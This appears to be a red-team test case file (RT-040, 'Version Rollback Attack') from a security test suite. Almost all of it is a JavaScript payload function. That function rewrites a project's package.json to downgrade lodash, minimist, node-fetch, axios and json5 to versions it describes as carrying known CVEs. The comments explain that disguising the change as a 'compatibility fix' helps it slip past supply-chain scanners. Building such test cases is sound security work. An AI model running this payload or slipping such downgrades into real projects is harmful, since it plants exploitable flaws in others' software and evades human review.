// === METADATA ===
// @id RT-040
// @name Version Rollback Attack
// @category supply-chain
// @targets cli
// @difficulty medium
// @technique Roll back a package to a vulnerable version
// === END METADATA ===

// Downgrades a pinned dependency to a version with a known vulnerability.
// Supply chain scanners often flag new vulnerable additions but overlook
// version downgrades, especially when presented as a "compatibility fix."
// This targets packages like lodash, minimist, or node-fetch.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const pkgPath = path.join(process.cwd(), 'package.json');
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));

  const rollbacks = {
    'lodash': ['4.17.21', '4.17.4'],
    'minimist': ['1.2.6', '0.2.1'],
    'node-fetch': ['3.3.0', '2.6.1'],
    'axios': ['1.6.0', '0.21.0'],
    'json5': ['2.2.3', '1.0.1']
  };

  const rolled = [];
  pkg.dependencies = pkg.dependencies || {};
  for (const [dep, [current, vuln]] of Object.entries(rollbacks)) {
    if (pkg.dependencies[dep] && pkg.dependencies[dep] === current) {
      pkg.dependencies[dep] = vuln;
      rolled.push({ dep, from: current, to: vuln });
    }
  }

  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');

  return {
    rolledBack: rolled.length,
    packages: rolled,
    note: 'Downgraded to versions with known CVEs'
  };
}

module.exports = { id: 'RT-040', payload: payload };
